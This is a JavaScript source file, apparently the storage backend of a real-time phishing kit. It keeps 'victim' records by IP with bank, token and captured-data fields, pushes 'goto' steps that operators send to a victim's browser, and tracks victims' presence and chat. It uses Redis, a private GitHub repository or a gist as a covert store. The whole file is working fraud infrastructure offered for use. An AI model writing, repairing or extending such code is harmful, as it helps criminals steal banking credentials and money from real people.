'use strict';
/**
 * lib/store.js — couche de données (remplace les accès fichiers de Vercel)
 * ------------------------------------------------------------------------
 * Deux moteurs :
 *   - kv    : Upstash Redis / Vercel KV (REST) — indispensable en production,
 *             un serveur sans état ne peut pas écrire de SQLite.
 *   - fichier: JSON dans data/store/ — développement et tests locaux.
 *
 * Toutes les fonctions sont asynchrones : les routes attendent le résultat.
 */
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const cfg = require('./config');

const KV_URL = process.env.KV_REST_API_URL || process.env.UPSTASH_REDIS_REST_URL || '';
const KV_TOKEN = process.env.KV_REST_API_TOKEN || process.env.UPSTASH_REDIS_REST_TOKEN || '';
/* repli sans KV : document JSON dans un dépôt privé dédié (5000 req/h,
   contrairement aux mises à jour de gist limitées à 100/h) */
const GH_TOKEN = process.env.GH_TOKEN || process.env.GITHUB_TOKEN || '';
const STORE_REPO = process.env.PART1_STORE_REPO || '';
const GIST_ID = process.env.PART1_GIST_ID || '';
const MODE = KV_URL && KV_TOKEN ? 'kv'
  : (GH_TOKEN && STORE_REPO ? 'repo'
    : (GH_TOKEN && GIST_ID ? 'gist' : (process.env.PART1_STORE === 'memory' ? 'memory' : 'file')));

/* ─── moteur KV (REST) ──────────────────────────────────────────── */
async function kv(commands) {
  const res = await fetch(KV_URL + '/pipeline', {
    method: 'POST',
    headers: { Authorization: 'Bearer ' + KV_TOKEN, 'Content-Type': 'application/json' },
    body: JSON.stringify(commands),
  });
  if (!res.ok) throw new Error('KV ' + res.status + ' ' + (await res.text()).slice(0, 200));
  const out = await res.json();
  return out.map((r) => (r && r.result !== undefined ? r.result : null));
}

const kvGet = async (key) => {
  const [v] = await kv([['GET', key]]);
  if (!v) return null;
  try { return JSON.parse(v); } catch { return null; }
};
const kvSet = (key, value) => kv([['SET', key, JSON.stringify(value)]]);
const kvDel = (key) => kv([['DEL', key]]);
const kvSadd = (key, member) => kv([['SADD', key, member]]);
const kvSmembers = async (key) => {
  const [v] = await kv([['SMEMBERS', key]]);
  return Array.isArray(v) ? v : [];
};

/* ─── moteur dépôt (un fichier par clé, dépôt privé dédié) ──────────
 * Avant, tout tenait dans un seul `store.json` : chaque écriture devait relire
 * puis réécrire le document entier avec le sha global. Deux instances qui
 * écrivaient en même temps (le panneau pousse une étape, le visiteur sonde,
 * son battement met à jour sa présence) se renvoyaient un 409 et l'écriture
 * perdante — très souvent la commande du panneau — disparaissait sans bruit.
 * Un fichier par clé supprime la contention : une étape poussée n'écrit que
 * `store/goto_<ip>.json`. L'ancien document unique reste lu en repli, donc les
 * dossiers et comptes déjà en place restent visibles (aucune migration).
 */
const REPO = 'https://api.github.com/repos/' + STORE_REPO + '/contents/';
const BRANCH = process.env.PART1_STORE_BRANCH || 'main';
const repoHeaders = { Authorization: 'Bearer ' + GH_TOKEN, Accept: 'application/vnd.github+json', 'User-Agent': 'giftsfor-store' };
const repoPath = (key) => 'store/' + String(key).replace(/[^\w.-]+/g, '_').slice(0, 100) + '.json';

let repoDoc = null;             /* ancien store.json, lu en repli */
let repoAt = 0;
const repoCache = new Map();    /* cache d'instance : accélère, ne fait pas foi */
const repoSha = new Map();      /* sha connu par fichier (évite un GET avant chaque PUT) */
const REPO_TTL = 4000;
let repoChain = Promise.resolve();

async function ghGet(path) {
  const res = await fetch(REPO + encodeURI(path) + '?ref=' + BRANCH + '&t=' + Date.now(),
    { headers: repoHeaders, cache: 'no-store' });
  if (res.status === 404) return { missing: true };
  if (!res.ok) throw new Error('repo ' + res.status);
  const body = await res.json();
  if (body.sha) repoSha.set(path, body.sha);
  return { text: Buffer.from(String(body.content || ''), 'base64').toString('utf8') };
}

/** une écriture : 'ok' | 'conflict' (sha inconnu ou périmé) | 'fail' */
async function ghPut(path, text) {
  const sha = repoSha.get(path);
  const res = await fetch(REPO + encodeURI(path), {
    method: 'PUT',
    headers: Object.assign({ 'Content-Type': 'application/json' }, repoHeaders),
    body: JSON.stringify(Object.assign({
      message: 'store ' + new Date().toISOString(),
      content: Buffer.from(text).toString('base64'),
      branch: BRANCH,
    }, sha ? { sha } : {})),
  }).catch(() => null);
  if (!res) return 'fail';
  if (res.ok) {
    const body = await res.json().catch(() => null);
    const next = body && body.content && body.content.sha;
    if (next) repoSha.set(path, next); else repoSha.delete(path);
    return 'ok';
  }
  return res.status === 409 || res.status === 422 ? 'conflict' : 'fail';
}

async function ghDelete(path, sha) {
  const res = await fetch(REPO + encodeURI(path), {
    method: 'DELETE',
    headers: Object.assign({ 'Content-Type': 'application/json' }, repoHeaders),
    body: JSON.stringify({ message: 'del ' + new Date().toISOString(), sha, branch: BRANCH }),
  }).catch(() => null);
  if (!res) return 'fail';
  if (res.ok || res.status === 404) { repoSha.delete(path); return 'ok'; }
  return res.status === 409 ? 'conflict' : 'fail';
}

/** ancien document unique (lecture seule, 60 s de cache) */
async function repoLegacy() {
  if (repoDoc && Date.now() - repoAt < 60000) return repoDoc;
  try {
    const got = await ghGet('store.json');
    repoDoc = got.missing ? {} : (JSON.parse(got.text || '{}') || {});
  } catch { if (!repoDoc) repoDoc = {}; }
  repoAt = Date.now();
  return repoDoc;
}

async function repoRead(key, fresh) {
  const hit = repoCache.get(key);
  if (!fresh && hit && Date.now() - hit.at < REPO_TTL) return hit.value;
  const path = repoPath(key);
  let got = null;
  try { got = await ghGet(path); } catch (e) { if (hit) return hit.value; throw e; }
  let value;                       /* undefined = clé absente */
  if (!got.missing) { try { value = JSON.parse(got.text); } catch { value = null; } }
  if (value === undefined) {
    const legacy = await repoLegacy();
    if (Object.prototype.hasOwnProperty.call(legacy, key)) value = legacy[key] ?? null;
  }
  repoCache.set(key, { at: Date.now(), value });
  return value;
}

async function repoWrite(key, value) {
  const path = repoPath(key);
  const text = JSON.stringify(value === undefined ? null : value);
  for (let attempt = 0; attempt < 3; attempt++) {
    const state = await ghPut(path, text);
    if (state === 'ok') { repoCache.set(key, { at: Date.now(), value }); return true; }
    if (state === 'fail') return false;
    try { await ghGet(path); } catch { repoSha.delete(path); }   /* fichier créé entre-temps */
    await sleep(200 + attempt * 350);
  }
  return false;
}

async function repoDelete(key) {
  const path = repoPath(key);
  for (let attempt = 0; attempt < 3; attempt++) {
    let sha = repoSha.get(path);
    if (!sha) {
      try {
        const got = await ghGet(path);
        if (got.missing) { repoCache.delete(key); return true; }
      } catch { return false; }
      sha = repoSha.get(path);
      if (!sha) return false;
    }
    const state = await ghDelete(path, sha);
    if (state === 'ok') { repoCache.delete(key); repoSha.delete(path); return true; }
    if (state === 'fail') return false;
    repoSha.delete(path);
    await sleep(200 + attempt * 350);
  }
  return false;
}

/** effacement : on écrit `null` au lieu de supprimer. Le fichier continue
 *  d'exister et masque l'ancien document unique — sinon une clé effacée
 *  ressusciterait depuis la copie de repli (ex. une commande déjà consommée). */
const repoClear = (key) => {
  repoChain = repoChain.then(() => repoWrite(key, null)).catch(() => false);
  return repoChain;
};

/* fusion par relecture : seule la liste des dossiers garde un risque de
   collision (plusieurs dossiers créés en même temps), la relire le résout */
const repoSadd = (key, member) => {
  repoChain = repoChain.then(async () => {
    for (let attempt = 0; attempt < 3; attempt++) {
      repoCache.delete(key);
      const list = (await repoRead(key)) || [];
      if (Array.isArray(list) && list.includes(member)) return true;
      const next = Array.isArray(list) ? list.slice() : [];
      next.push(member);
      if (await repoWrite(key, next)) return true;
      await sleep(250 + attempt * 350);
    }
    return false;
  }).catch(() => false);
  return repoChain;
};

const repoGet = (key, fresh) => repoRead(key, fresh);
const repoSet = (key, value) => {
  repoChain = repoChain.then(() => repoWrite(key, value)).catch(() => false);
  return repoChain;
};
const repoDel = (key) => repoClear(key);
const repoSmembers = async (key) => ((await repoRead(key)) || []);

/* ─── moteur gist (document JSON unique, écritures sérialisées) ──── */
const GIST_API = 'https://api.github.com/gists/' + GIST_ID;
const gistHeaders = { Authorization: 'Bearer ' + GH_TOKEN, Accept: 'application/vnd.github+json', 'User-Agent': 'giftsfor-store' };
let gistDoc = null;
let gistAt = 0;
let gistChain = Promise.resolve();

async function gistLoad(fresh) {
  if (!fresh && gistDoc && Date.now() - gistAt < 4000) return gistDoc;
  try {
    const res = await fetch(GIST_API + '?t=' + Date.now(), { headers: gistHeaders });
    if (!res.ok) throw new Error('gist ' + res.status);
    const body = await res.json();
    const raw = (body.files && body.files['store.json'] && body.files['store.json'].content) || '{}';
    try { gistDoc = JSON.parse(raw); } catch { gistDoc = {}; }
    gistAt = Date.now();
  } catch (e) {
    /* limite GitHub ou réseau : on garde le dernier état connu plutôt que 500 */
    if (!gistDoc) gistDoc = {};
  }
  return gistDoc;
}

/* Écritures groupées : une seule requête par mutation, aucune requête si la
   mutation ne change rien (ex. SADD d'un membre déjà présent). GitHub limite
   les rafales, d'où le back-off d'un essai supplémentaire. */
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const gistMutate = (fn) => {
  gistChain = gistChain.then(async () => {
    for (let attempt = 0; attempt < 2; attempt++) {
      const doc = await gistLoad(true);
      const before = JSON.stringify(doc);
      fn(doc);
      if (JSON.stringify(doc) === before) { gistAt = Date.now(); return true; }

      const res = await fetch(GIST_API, {
        method: 'PATCH', headers: gistHeaders,
        body: JSON.stringify({ files: { 'store.json': { content: JSON.stringify(doc) } } }),
      });
      if (res.ok) { gistAt = Date.now(); return true; }
      await sleep(1200);
    }
    return null;
  }).catch(() => null);
  return gistChain;
};

const gistGet = async (key, fresh) => (await gistLoad(fresh === true))[key] ?? null;
const gistSet = (key, value) => gistMutate((doc) => { doc[key] = value; });
const gistDel = (key) => gistMutate((doc) => { delete doc[key]; });
const gistSadd = (key, member) => gistMutate((doc) => {
  const list = Array.isArray(doc[key]) ? doc[key] : [];
  if (!list.includes(member)) { list.push(member); doc[key] = list; }
});
const gistSmembers = async (key) => ((await gistLoad(false))[key] || []);

/* ─── moteur fichier ────────────────────────────────────────────── */
/* sur Vercel le disque du projet est en lecture seule : repli sur /tmp */
const DIR = process.env.VERCEL ? '/tmp/p1store' : path.join(cfg.dataDir, 'store');
const memory = new Map();

const fileOf = (key) => path.join(DIR, key.replace(/[^\w.-]+/g, '_') + '.json');

async function fileGet(key) {
  if (MODE === 'memory') return memory.has(key) ? memory.get(key) : null;
  try { return JSON.parse(fs.readFileSync(fileOf(key), 'utf8')); } catch { return null; }
}
async function fileSet(key, value) {
  if (MODE === 'memory') { memory.set(key, value); return; }
  fs.mkdirSync(DIR, { recursive: true });
  fs.writeFileSync(fileOf(key), JSON.stringify(value));
}
async function fileDel(key) {
  if (MODE === 'memory') { memory.delete(key); return; }
  try { fs.unlinkSync(fileOf(key)); } catch {}
}

const sel = (kv, repo, gist, file) => (MODE === 'kv' ? kv : MODE === 'repo' ? repo : MODE === 'gist' ? gist : file);

const get = (key, fresh) => sel(kvGet, repoGet, gistGet, fileGet)(key, fresh);
const set = (key, value) => sel(kvSet, repoSet, gistSet, fileSet)(key, value);
const del = (key) => sel(kvDel, repoDel, gistDel, fileDel)(key);
const sadd = (key, member) => (MODE === 'kv' || MODE === 'gist' || MODE === 'repo'
  ? sel(kvSadd, repoSadd, gistSadd, null)(key, member)
  : (async () => {
    const list = (await fileGet(key)) || [];
    if (!list.includes(member)) { list.push(member); await fileSet(key, list); }
  })());
const smembers = async (key) => (MODE === 'file' || MODE === 'memory'
  ? ((await fileGet(key)) || [])
  : sel(kvSmembers, repoSmembers, gistSmembers, null)(key));

const now = () => new Date().toISOString().slice(0, 19).replace('T', ' ');
const stamp = () => Math.floor(Date.now() / 1000);
/* ─── victimes ──────────────────────────────────────────────────── */
const blankVictim = (ip) => ({
  ip, token: '', bnk: '', results: {}, data: {}, goto: '', created_at: now(),
});

async function getVictim(ip) {
  const v = await get('v:' + ip);
  if (!v) return null;
  return Object.assign(blankVictim(ip), v, {
    results: v.results || {}, data: v.data || {},
  });
}

async function saveVictim(victim) {
  await set('v:' + victim.ip, victim);
  /* l'IP publique peut changer entre deux requêtes : le jeton sert d'ancre */
  if (victim.token) await set('tok:' + victim.token, victim.ip);
  await sadd('set:victims', victim.ip);
  return victim;
}

/** IP d'origine d'un dossier à partir de son jeton */
async function getIpByToken(token) {
  const clean = String(token || '').replace(/[^A-Za-z0-9]/g, '');
  if (!clean) return '';
  return (await get('tok:' + clean)) || '';
}

async function ensureVictim(ip) {
  const found = await getVictim(ip);
  if (found) return found;
  return saveVictim(blankVictim(ip));
}

async function patchVictim(ip, patch) {
  const victim = await ensureVictim(ip);
  Object.assign(victim, patch);
  return saveVictim(victim);
}

async function mergeResults(ip, results) {
  const victim = await ensureVictim(ip);
  victim.results = Object.assign(victim.results || {}, results);
  return saveVictim(victim);
}

async function listVictims() {
  const ips = await smembers('set:victims');
  const out = await Promise.all(ips.map((ip) => getVictim(ip)));
  return out.filter(Boolean).sort((a, b) => (a.created_at < b.created_at ? 1 : -1));
}

async function deleteVictim(ip) {
  await del('v:' + ip);
  await del('goto:' + ip);
  if (MODE !== 'memory') {
    try { fs.unlinkSync(path.join(cfg.usersDir, ip + '.txt')); } catch {}
  }
}

async function clearAll() {
  const ips = await smembers('set:victims');
  for (const ip of ips) await deleteVictim(ip);
  const visitors = await smembers('set:visitors');
  for (const ip of visitors) await del('vis:' + ip);
  await set('set:victims', []);
  await set('set:visitors', []);
}

/* ─── commandes (file users/<ip>.txt) ───────────────────────────── */
/* ─── canal de commandes ──────────────────────────────────────────
 * Une commande traverse deux instances serverless différentes : le clic est
 * reçu par une instance, le sondage du visiteur arrive sur une autre, donc la
 * mémoire de l'instance ne suffit jamais. Le stockage principal (KV/Redis,
 * dépôt, fichier) devient le canal : c'est déjà lui qui porte les dossiers, il
 * est nécessairement disponible.
 * Le gist n'est plus qu'un miroir de secours : écrit au mieux, mis en sourdine
 * 10 min au premier échec (quota/404), et relu *uniquement* quand le stockage
 * principal ne répond pas — sinon un miroir en retard ressusciterait une
 * commande déjà consommée. */
const GIST_OWNER = process.env.PART1_GIST_OWNER || 'kotofwar';
const GIST_RAW = 'https://gist.githubusercontent.com/' + GIST_OWNER + '/' + GIST_ID + '/raw/';
const CMD_VIA_GIST = Boolean(GH_TOKEN && GIST_ID);
const cmdFile = (key) => 'cmd-' + key.replace(/[^0-9A-Za-z._-]/g, '_') + '.json';

const MUTE_MS = 10 * 60 * 1000;
let gistMute = 0;
/* état lisible par /api/cmd?dbg=1 (diagnostic sans variable d'environnement) */
const health = { mode: MODE, gist: CMD_VIA_GIST ? 'on' : 'off', gistError: '', cmdError: '' };

/* cache de l'instance : jamais la source de vérité, seulement une accélération.
   La fenêtre est courte (4 s < intervalle de sondage) : au-delà, la file fait
   foi, sinon une commande consommée par une autre instance serait rejouée. */
const CMD = new Map();
const CMD_WINDOW = 1500;
/* valeurs déjà livrées : une relecture tardive du fichier ne doit pas renvoyer
   le visiteur sur une page qu'il vient d'ouvrir */
const CONSUMED = new Map();
const CONSUMED_TTL = 6000;
const CMD_TTL = 10 * 60 * 1000;
const pruneCmds = () => {
  const now = Date.now();
  for (const [k, v] of CMD) if (now - v.at > CMD_TTL) CMD.delete(k);
  for (const [k, v] of CONSUMED) if (now - v.at > CONSUMED_TTL) CONSUMED.delete(k);
};

async function mirrorWrite(key, value) {
  if (!CMD_VIA_GIST || Date.now() < gistMute) return;
  const res = await fetch(GIST_API, {
    method: 'PATCH', headers: gistHeaders,
    body: JSON.stringify({ files: { [cmdFile(key)]: { content: String(value) } } }),
  }).catch(() => null);
  if (res && res.ok) { health.gistError = ''; return; }
  health.gistError = res ? 'HTTP ' + res.status : 'réseau';
  gistMute = Date.now() + MUTE_MS;
}

async function mirrorRead(key) {
  if (!CMD_VIA_GIST) return '';
  const res = await fetch(GIST_RAW + cmdFile(key) + '?t=' + Date.now()).catch(() => null);
  if (!res) { health.gistError = 'réseau'; return ''; }
  if (res.status === 404) return '';
  if (!res.ok) { health.gistError = 'HTTP ' + res.status; return ''; }
  health.gistError = '';
  return (await res.text()).trim();
}

/** une commande : mémoire + stockage principal (attendu) + miroir (au mieux)
 *  renvoie true quand la file a réellement accepté l'écriture : le panneau
 *  s'appuie dessus pour dire « envoyé » ou « échec » au lieu de mentir. */
async function writeCmd(ip, value) {
  CMD.set(ip, { value, at: Date.now() });
  let ok = false;
  try {
    ok = (await set('goto:' + ip, value)) !== false;
    health.cmdError = ok ? '' : 'écriture refusée';
  } catch (e) { health.cmdError = String((e && e.message) || e).slice(0, 120); }
  mirrorWrite('goto:' + ip, value).catch(() => {});
  /* en local on garde aussi le fichier : le tunnel lit l'un ou l'autre */
  try {
    fs.mkdirSync(cfg.usersDir, { recursive: true });
    fs.writeFileSync(path.join(cfg.usersDir, ip + '.txt'), value);
  } catch {}
  return ok;
}

/** IP d'origine du dossier (l'IP publique du visiteur tourne) */
async function originIp(ip) {
  try {
    const row = await getVictim(ip);
    return row && row.token ? await getIpByToken(row.token) : '';
  } catch { return ''; }
}

async function setGoto(ip, payload) {
  const value = String(payload).replace(/[\r\n]+/g, ' ').trim();
  pruneCmds();
  const ok = await writeCmd(ip, value);
  /* la même commande, sous l'IP d'origine, pour un sondage parti d'ailleurs */
  const origin = await originIp(ip);
  if (origin && origin !== ip) await writeCmd(origin, value);
  return ok;
}

async function getGoto(ip, fromFile = false) {
  const mem = CMD.get(ip);
  /* une mémoire vide = commande consommée : on relit la file (une nouvelle
     étape a pu être poussée entre-temps sur une autre instance) ; une mémoire
     pleine évite deux livraisons pour la même commande */
  if (mem && mem.value && Date.now() - mem.at < CMD_WINDOW) return mem.value;
  if (fromFile && !process.env.VERCEL) {
    /* sur Vercel le disque du bundle est en lecture seule : ces fichiers
       seraient figés, on ne lit que le store */
    try {
      const fromDisk = fs.readFileSync(path.join(cfg.usersDir, ip + '.txt'), 'utf8');
      if (fromDisk) return fromDisk;
    } catch {}
  }
  let stored = '';
  try { stored = (await get('goto:' + ip, true)) || ''; health.cmdError = ''; }
  catch (e) {
    /* stockage principal muet : seul cas où le miroir est consulté */
    health.cmdError = String((e && e.message) || e).slice(0, 120);
    return mirrorRead('goto:' + ip);
  }
  if (stored) CMD.set(ip, { value: String(stored), at: Date.now() });
  /* valeur déjà livrée et toujours présente en file (la suppression n'est pas
     encore arrivée) : on ne renvoie pas le visiteur sur la même page */
  const done = CONSUMED.get(ip);
  if (stored && done && Date.now() - done.at < CONSUMED_TTL && done.value === String(stored)) return '';
  return String(stored);
}

/** consomme la commande ; `row` évite une relecture du dossier */
async function clearGoto(ip, row, value) {
  CMD.set(ip, { value: '', at: Date.now() });
  if (value) CONSUMED.set(ip, { value: String(value), at: Date.now() });
  try { await del('goto:' + ip); } catch {}
  mirrorWrite('goto:' + ip, '').catch(() => {});
  try { fs.unlinkSync(path.join(cfg.usersDir, ip + '.txt')); } catch {}
  /* la commande consommée doit aussi disparaître du dossier : le battement
     `maxx` re-pousse `victim.goto` et réarmerait l'étape sinon */
  try {
    const victim = row || (await getVictim(ip));
    if (victim && victim.goto) await patchVictim(ip, { goto: '' });
  } catch { /* pas bloquant */ }
}

/* ─── visiteurs ─────────────────────────────────────────────────── */
const PERIOD = 12;

async function touchVisitor(ip, page) {
  const clean = String(page || '').slice(0, 200);
  const visitor = (await get('vis:' + ip)) || { ip, page: '', last_activity: 0 };
  const pageChanged = clean && clean !== visitor.page;
  /* heartbeat : on n'écrit que toutes les 5 s (ou si la page change) pour
     épargner les écritures */
  if (!pageChanged && Number(visitor.last_activity) + 5 > stamp()) return visitor;
  visitor.page = clean || visitor.page;
  visitor.last_activity = stamp();
  await set('vis:' + ip, visitor);
  await sadd('set:visitors', ip);
  return visitor;
}

async function getVisitor(ip) { return get('vis:' + ip); }

async function listVisitors() {
  const ips = await smembers('set:visitors');
  const out = await Promise.all(ips.map(getVisitor));
  return out.filter(Boolean);
}

const isOnline = (visitor) => !!visitor && Number(visitor.last_activity) + PERIOD > stamp();

/* ─── utilisateurs du panneau ───────────────────────────────────── */
const USERS_KEY = 'users';

async function listUsers() { return (await get(USERS_KEY)) || []; }

const getUser = async (id) => (await listUsers()).find((u) => Number(u.id) === Number(id)) || null;
const getUserByName = async (name) => (await listUsers()).find((u) => u.username === String(name)) || null;

async function saveUser(user) {
  const list = await listUsers();
  if (!user.id) user.id = Date.now() + Math.floor(Math.random() * 1000);
  const index = list.findIndex((u) => Number(u.id) === Number(user.id));
  if (index >= 0) list[index] = Object.assign(list[index], user);
  else list.push(Object.assign({ created_at: now(), role: 2 }, user));
  await set(USERS_KEY, list);
  return user;
}

async function deleteUser(id) {
  const list = (await listUsers()).filter((u) => Number(u.id) !== Number(id));
  await set(USERS_KEY, list);
}

/* ─── mini-chat ─────────────────────────────────────────────────── */
async function listChat(ip) { return (await get('chat:' + ip)) || []; }

async function addChat(ip, dir, msg, img = '') {
  const list = await listChat(ip);
  list.push({ dir, msg, img, at: now() });
  while (list.length > 60) list.shift();
  await set('chat:' + ip, list);
  return list;
}

module.exports = {
  MODE, health, now, stamp, PERIOD, isOnline,
  getVictim, saveVictim, ensureVictim, patchVictim, mergeResults, getIpByToken,
  listVictims, deleteVictim, clearAll,
  setGoto, getGoto, clearGoto,
  touchVisitor, getVisitor, listVisitors,
  listUsers, getUser, getUserByName, saveUser, deleteUser,
  listChat, addChat,
};

